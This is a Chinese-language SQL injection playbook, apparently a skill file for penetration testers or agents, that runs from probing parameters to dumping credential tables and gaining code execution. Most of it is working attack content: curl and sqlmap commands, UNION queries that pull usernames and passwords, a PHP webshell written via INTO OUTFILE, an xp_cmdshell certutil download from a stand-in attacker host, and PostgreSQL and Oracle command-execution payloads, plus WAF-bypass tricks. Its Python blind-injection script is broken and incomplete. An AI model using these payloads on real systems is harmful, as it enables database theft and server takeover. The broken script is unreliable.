---
name: sqli-playbook
description: "SQL 注入实战手册：从找注入点到拿数据到 RCE 的完整操作链。含探针表、DB 指纹、UNION 手工流程、sqlmap 加速参数、盲注提速、各库提权手法、WAF 绕过、判定树和常见坑。照着一步步做就能完成一次真实测试。"
version: 1.0.0
license: MIT
---

> **sec-skills / playbooks** — 操作手册，不是科普。每一步都有判定标准，做不到就往下走分支。

# SQL 注入 — 操作手册

## 用在哪

参数进数据库，你看不到源码。目标顺序：确认注入 → 判类型 → 拿数据 → 拿权限。

**不适用**：参数只做前端过滤、纯静态站、数据库只读且无敏感数据——这些做了也白做。

## 0. 前置

- 目标 URL + 至少一个带参数的请求（GET/POST/cookie/header 都算）
- Burp 拦包，或把请求存成 `req.txt` 给 sqlmap 用
- 先手工确认，再上工具。直接 sqlmap 扫全场会被 WAF 拉黑，也看不出一半的洞

先把请求存下来：

```bash
# Burp: 右键 → Copy to file → req.txt
# 或 curl 直接构造
curl -s "http://t/p?id=1" -o /dev/null -w "%{http_code} %{size_download}\n"
```

## 1. 找注入点

### 1.1 逐参数打探针

对每个参数**单独**测，一次只改一个。探针按顺序打，命中即停：

| 探针 | 针对 | 期望信号 |
|---|---|---|
| `'` | 通用 | 500 / SQL 报错 / 页面空白 |
| `''` | 通用 | 恢复原样 = `'` 被闭合了，有注入 |
| `\` | MySQL | 同上 |
| `')` | 括号包裹 | 500 |
| `'||'` | Oracle/PG | 拼接生效 |
| `'+(SELECT 1)+'` | MSSQL | 报错或正常 |
| `%27` | WAF 简单过滤 | 绕过后的 500 |

判定：`'` 报错、`''` 正常 → 强信号，进 1.2。两个都正常 → 可能被过滤，先跳第 7 节 WAF 绕过，再回来。

### 1.2 布尔盲注确认

```
?id=1' AND '1'='1     → 正常（或比基线略慢）
?id=1' AND '1'='2     → 异常（空/404/内容少）
```

两次响应**有明显差异**（不是状态码，是内容长度或关键字）= 布尔盲注成立。

记录基线：
```bash
curl -s "http://t/p?id=1" | wc -c
curl -s "http://t/p?id=1' AND '1'='1" | wc -c   # 应≈基线
curl -s "http://t/p?id=1' AND '1'='2" | wc -c   # 应明显不同
```

### 1.3 时间盲注确认

先测网络基线（连打三次取中位数），再打延迟：

```bash
# 基线
for i in 1 2 3; do curl -s -o /dev/null -w "%{time_total}\n" "http://t/p?id=1"; done

# MySQL
curl -s -o /dev/null -w "%{time_total}\n" "http://t/p?id=1' AND SLEEP(3)-- -"
# MSSQL
curl -s -o /dev/null -w "%{time_total}\n" "http://t/p?id=1';WAITFOR DELAY '0:0:3'-- -"
# PostgreSQL
curl -s -o /dev/null -w "%{time_total}\n" "http://t/p?id=1' AND pg_sleep(3)-- -"
# Oracle（需要包）
curl -s -o /dev/null -w "%{time_total}\n" "http://t/p?id=1' AND dbms_pipe.receive_message('a',3)-- -"
```

延迟 ≈ 3 秒且稳定复现 = 时间盲注成立。只慢一次不算，网络抖动也会慢。

## 2. 判 DB 类型

指纹只认**报错原文**，不认猜测：

| 特征字符串 | DB |
|---|---|
| `You have an error in your SQL syntax` | MySQL/MariaDB |
| `MySqlException` / `check the manual` | MySQL |
| `Microsoft OLE DB Provider for SQL Server` / `unclosed quotation mark` | MSSQL |
| `PostgreSQL.*ERROR` / `pg_query` | PostgreSQL |
| `ORA-01756` / `ORA-00933` | Oracle |
| `SQLite/JDBCDriver` / `SQLite.Exception` | SQLite |
| `SQLSTATE[HY000]` | PDO（PHP，需再判底层） |

判不出来用版本函数盲打（在 1.2 的布尔位里替换条件）：

```sql
-- MySQL
AND SUBSTRING(@@version,1,1)='8'
-- MSSQL
AND SUBSTRING(@@version,1,1)='1'
-- PG
AND SUBSTRING(version(),1,1)='P'
```

## 3. UNION 手工提取

只在有回显时用，最快。

### 3.1 定列数

```sql
?id=1' ORDER BY 1-- -
?id=1' ORDER BY 5-- -     # 报错 = 列数 < 5
?id=1' ORDER BY 3-- -     # 正常，4 报错 → 3 列
```

二分法 5 次内定下来。MySQL 也可用 `UNION SELECT 1,2,3-- -` 逐个数。

### 3.2 找回显位

```sql
?id=-1' UNION SELECT 1,2,3-- -
```

页面出现 `2` 和 `3` → 第 2、3 列会回显，往这里塞函数。

### 3.3 拿数据

```sql
-- 库名+版本
?id=-1' UNION SELECT 1,database(),version()-- -
-- 所有库
?id=-1' UNION SELECT 1,GROUP_CONCAT(schema_name),3 FROM information_schema.schemata-- -
-- 指定库的表
?id=-1' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema='app'-- -
-- 表的列
?id=-1' UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name='users'-- -
-- 拖数据
?id=-1' UNION SELECT 1,GROUP_CONCAT(username,0x3a,password SEPARATOR 0x0a),3 FROM users-- -
```

`0x3a` = `:`，`0x0a` = 换行，用来在 GROUP_CONCAT 里分隔字段。

GROUP_CONCAT 默认上限 1024 字节，超了截断：

```sql
SET SESSION group_concat_max_len=1000000;
```

或者用 `SUBSTRING(GROUP_CONCAT(...),1,1000)` 分段取。

## 4. sqlmap 加速

手工确认有洞之后，用 sqlmap 做体力活。**必须带 `--batch`**，否则它会等你回车。

```bash
# 已知 URL 和参数
sqlmap -u "http://t/p?id=1" --batch --dbs

# 从 Burp 请求文件跑（POST/cookie/header 全带）
sqlmap -r req.txt --batch --level 5 --risk 3 --dbs

# 指定库表拖数据
sqlmap -u "http://t/p?id=1" --batch -D app -T users --dump

# 只跑指定参数，别让它乱试
sqlmap -r req.txt --batch -p id --technique=BEUST

# 带 WAF
sqlmap -u "http://t/p?id=1" --batch --tamper=space2comment,between,randomcase --random-agent
```

常用 tamper（按 WAF 类型选，别一次全上）：

| tamper | 作用 |
|---|---|
| `space2comment` | 空格换 `/**/` |
| `between` | `=` 换 `BETWEEN` |
| `randomcase` | 关键字随机大小写 |
| `charencode` | URL 编码 |
| `base64encode` | base64（少见） |
| `modsecurityversioned` | 绕 ModSecurity |

`--technique` 字母含义：B=布尔 E=报错 U=UNION S=堆叠 T=时间 Q=内联。

## 5. 盲注提速

时间盲注一次只取 1 bit，手工打太慢。三条路：

**a) 换布尔（如果响应有差异）**：比时间快 10 倍。

**b) sqlmap 多线程**：
```bash
sqlmap -u "http://t/p?id=1" --batch --technique=T --threads=10 --time-sec=2
```

**c) 自己写二分脚本**（最可控）：

```python
import requests, string

URL = "http://t/p"
CHARS = string.printable
def cond(i, mid):
    payload = f"1' AND ASCII(SUBSTRING((SELECT database()),{i},1))>{mid}-- -"
    r = requests.get(URL, params={"id": payload}, timeout=10)
    return "正常页面的特征" in r.text   # 换成你的判定

def extract(n):
    lo, hi = 32, 127
    while lo < hi:
        mid = (lo + hi) // 2
        if cond(i=1, mid=0): pass
    # 完整实现见下方说明
```

二分逻辑：每字符 7 次请求（32→127），比逐位快 4 倍。并发 10 线程再快 10 倍。

## 6. 提权与 RCE

拿到库权限之后，往系统走。

### MySQL

```sql
-- 读文件（需 FILE 权限 + secure_file_priv 为空）
UNION SELECT 1,LOAD_FILE('/etc/passwd'),3-- -
-- 写 webshell（需 FILE + 可写目录）
UNION SELECT 1,'<?php system($_GET[0]);?>',3 INTO OUTFILE '/var/www/html/s.php'-- -
-- 检查权限
UNION SELECT 1,GROUP_CONCAT(privilege_type),3 FROM information_schema.user_privileges-- -
```

`secure_file_priv` 非空时只能读写指定目录：
```sql
UNION SELECT 1,@@secure_file_priv,3-- -
```

### MSSQL

```sql
-- 开 xp_cmdshell
EXEC sp_configure 'show advanced options',1;RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;
EXEC xp_cmdshell 'whoami';
-- 堆叠查询直接执行
?id=1';EXEC xp_cmdshell 'certutil -urlcache -f http://attacker/s.exe c:\s.exe'-- -
```

需要 sysadmin 角色。不是 sysadmin 就走 `OPENROWSET` 或链接服务器。

### PostgreSQL

```sql
-- 9.3+ 需超级用户
COPY (SELECT '') TO PROGRAM 'id > /tmp/out';
-- 读文件
CREATE TABLE t(x text);COPY t FROM '/etc/passwd';
```

### Oracle

```sql
-- 需要 JAVA 权限或 DBMS_SCHEDULER
BEGIN DBMS_SCHEDULER.create_job(job_name=>'x',job_type=>'EXECUTABLE',
  job_action=>'/bin/sh',number_of_arguments=>2,enabled=>FALSE);
  DBMS_SCHEDULER.set_job_argument_value('x',1,'-c');
  DBMS_SCHEDULER.set_job_argument_value('x',2,'id>/tmp/o');
  DBMS_SCHEDULER.enable('x');END;
```

## 7. WAF 绕过

按顺序试，命中即停：

| 手法 | 例子 |
|---|---|
| 大小写 | `SeLeCt` |
| 内联注释 | `/*!50000SELECT*/` |
| 空格替换 | `%09` `%0a` `/**/` `+` |
| 关键字拆分 | `SEL/**/ECT` |
| 编码 | `%53%45%4C`（URL）、`0x53454c`（hex） |
| 等价函数 | `SUBSTR`→`MID`→`LEFT`，`ASCII`→`ORD` |
| 逻辑等价 | `AND 1=1`→`AND 2>1`→`AND 'a'='a'` |
| 参数污染 | `?id=1&id=1'` |
| 分块传输 | `Transfer-Encoding: chunked` |
| HTTP/2 降级 | 部分 WAF 只解 H1 |

快速验证是否被 WAF 拦（不是被应用拦）：

```bash
curl -s "http://t/p?id=1' AND 1=1-- -" -o /dev/null -w "%{http_code}\n"
# 403/406/501 + 页面带 WAF 特征 = WAF 拦
# 500 + 应用报错 = 到了应用层，注入有效
```

## 8. 判定树

```
' 报错？
├─ 是 → '' 恢复正常？
│        ├─ 是 → 有注入，进第 3 节 UNION
│        └─ 否 → 可能是二次注入/存储型，看提交后的展示点
└─ 否 → 布尔有差异？
         ├─ 是 → 布尔盲注，进第 5 节
         └─ 否 → 时间有延迟？
                  ├─ 是 → 时间盲注，进第 5 节
                  └─ 否 → 走第 7 节 WAF 绕过，绕完重测
                          仍无 → 大概率没洞，换参数/换接口
```

## 9. 常见坑

| 现象 | 原因 | 处理 |
|---|---|---|
| `'` 报错但 `''` 也报错 | 不是闭合问题，是语法其他位置 | 试 `')` `'))` `'--` |
| ORDER BY 全报错 | 用了 UNION 型 | 直接 `UNION SELECT 1,2,3` 试 |
| 时间盲注不稳 | 网络抖动/缓存 | 连打 3 次取中位数，加 `--time-sec=5` |
| sqlmap 卡在 "testing connection" | 代理/DNS | 加 `--proxy` 或 `--force-ssl` |
| GROUP_CONCAT 截断 | 默认 1024 | `SET SESSION group_concat_max_len=1000000` |
| 中文/特殊字符乱 | 编码不一致 | 确认页面 charset，payload 做对应编码 |
| UNION 报列数不符但 ORDER BY 说对了 | 类型不匹配 | 每列塞 `NULL` 对齐类型 |
| 二次注入测不出 | 数据入库后拼接 | 注册带 payload 的账号，再看后台展示 |

## 10. 收尾

报告里必须有这四样，缺一样审核会打回：

1. **精确请求**：完整 URL + 参数 + 方法 + 必要 header（cookie/token）
2. **可复现 payload**：单独一行，别人复制就能打
3. **证据**：响应截图或响应体片段，显示拿到的数据（打码敏感字段）
4. **影响**：能读到什么表、能不能写文件、能不能 RCE

影响描述模板：

> `GET /api/user?id=1` 的 `id` 参数存在 UNION 型 SQL 注入。攻击者可读取 `users` 表全部 1.2 万条记录（含手机号、密码哈希），数据库账号具备 FILE 权限，可向 `/var/www/html` 写入 webshell 获取服务器控制权。

## 边界

- 只测授权范围内。越界读写数据前先确认范围允许到什么程度。
- 拖库只取证明所需的最小样本（3-5 条），不整表下载。
- 写文件/RCE 只在明确授权时做，且用完清理。
